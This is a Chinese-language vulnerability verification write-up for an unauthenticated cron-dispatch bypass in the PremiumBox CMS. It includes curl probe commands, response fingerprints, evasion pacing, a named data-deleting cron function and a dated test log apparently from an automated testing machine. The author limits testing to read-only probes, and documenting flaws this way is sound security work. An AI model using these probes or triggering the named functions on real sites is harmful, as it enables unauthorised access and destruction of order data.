# PremiumBox /cron.html check_hash_cron() fail-open：未认证进入 cron 调度分发层

## 0. 适用面与前置
- 目标跑 **PremiumBox**（PHP CMS；除常规 Web 根外存在 `premium/`、`moduls/` 目录，`moduls/*/cron.php` 为定时任务实现）。
- 入口固定两个：`/cron.html`、`/cron-<action>.html`。
- **零账号、零 Cookie、零 token**，`hcron` 参数填任意值。
- 全程只读探测；**禁止**用真实 action 名试探（见 §4）。

## 1. 原理
`premium/includes/init_cron.php`（约 27–45 行）：

```php
function check_hash_cron() {
    if (!defined('PN_HASH_CRON') || PN_HASH_CRON == '') return 1;   // ← fail-open
    return (isset($_GET['hcron']) && $_GET['hcron'] === PN_HASH_CRON) ? 1 : 0;
}
```

站点未在配置里定义非空 `PN_HASH_CRON`（默认安装常见）时，`check_hash_cron()` 恒返回 1 ⇒ 任意匿名请求都进入 `go_pn_cron_func()` 的 action 分发分支，调用 `moduls/*/cron.php` 中以**系统身份**注册的 cron 函数（本实例 26 个）。

## 2. 两发定性（只读，无副作用）

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 门本身：hcron 填任意错误值
curl -sS --noproxy '*' -A "$UA" -o c1 -w '%{http_code} %{size_download}\n' "$T/cron.html?hcron=zzqbad"
iconv -f cp1251 -t utf-8 c1
# 期望：200 18  →  Выполнено

# ② 派发层：action 名必须是随机串，绝不能填真实 cron 函数名
curl -sS --noproxy '*' -A "$UA" -o c2 -w '%{http_code} %{size_download}\n' "$T/cron-zzq9x7v3.html?hcron=zzqbad"
iconv -f cp1251 -t utf-8 c2
# 期望：200 88  →  Ошибка! Неверная команда для планировщика задач
```

为什么这两发就能定性（都可回溯到源码分支位置）：

| 观测 | 源码位置 | 结论 |
|---|---|---|
| 18B / 「Выполнено」 | 只在 `if (check_hash_cron() == 1)` 分支内 echo | hash 校验**未生效**（fail-open） |
| 88B / 「Неверная команда для планировщика задач」 | `go_pn_cron_func()` 的 else 分支，位于 `check_hash_cron()` 门**内部** | 请求已穿透 hash 门到达 action 派发层 |
| 随机 action 名 | 不匹配任何 `pn_*` 函数 | 未触发真实 cron 函数（安全） |

`content-length` 是稳定指纹（18 / 88），比正文编码更好判——站点输出 cp1251，直接 `grep` UTF-8 中文/俄文会空手。

## 3. 确认函数面（只用静态手段）
真实 action 名 = `moduls/*/cron.php` 中注册的 `pn_*` 函数名。获取途径只有静态的：
- 源码/备份/泄露的 `moduls/*/cron.php`；
- 后台任务列表页面（需先有后台权限）；
- 公开仓库中同版本的 PremiumBox。

**不要在线枚举猜名**：该框架没有「只判存在」的探针，名字一旦命中就立刻以系统权限执行函数体。

## 4. 破坏力边界（必读）
- 例：`moduls/archive_bids/cron.php` 的 `pn_archives_bids` 会把 `exchange_bids` 订单与 `bids_meta` 迁移后 **DELETE** —— 直接毁订单库。
- 因此验证只做到 §2 两发；看到 88B 就够了，不要再往前走一步。
- 真要评估单函数影响，用源码静态读，不要在生产上执行。

## 5. 判准与失败原因

| 现象 | 含义 / 处理 |
|---|---|
| `/cron.html?hcron=<任意>` → 200 / 18B「Выполнено」 | fail-open 成立 |
| 同一请求 → 403 / 登录页 / 其他长度 | `PN_HASH_CRON` 已正确配置，需带正确 hcron；本条不成立 |
| `/cron-<随机>.html` → 200 / 88B | 已进入分发层（配合上一条即完整证明） |
| `/cron-<x>.html` → 404 | 该 action 路由未启用，或 rewrite 未开启；先确认 `/cron.html` 本身可达 |
| 响应是 502 / 连接被重置 | 走了 mitm 代理。必须 `--noproxy '*'`（python 用 `trust_env=False`） |
| 正文乱码 | cp1251 编码，`iconv -f cp1251 -t utf-8` 后再读 |

节奏：串行 ≥1.8s，本实例 17 请求 / 8 分钟未触发任何拦截。

## 6. 实测记录
- 2026-11-12 17:39–17:47 UTC，ARTEX 执行机（Windows/Git Bash + python3 requests，trust_env=False），共 17 请求。
- `/cron.html?hcron=zzqbad` → 200 / 18B / Выполнено。
- `/cron-zzq9x7v3.html?hcron=zzqbad` → 200 / 88B / Ошибка! Неверная команда для планировщика задач。
- 源码 `premium/includes/init_cron.php:27-45` 确认未定义 `PN_HASH_CRON` 时 `return 1`。
- 原始响应：`/root/artex/data/tasks/228/i116295/cron_bad.raw`、`cron_named_bogus.raw`。
- 未执行任何真实 action；`pn_archives_bids` 的删除行为仅由源码静态判定。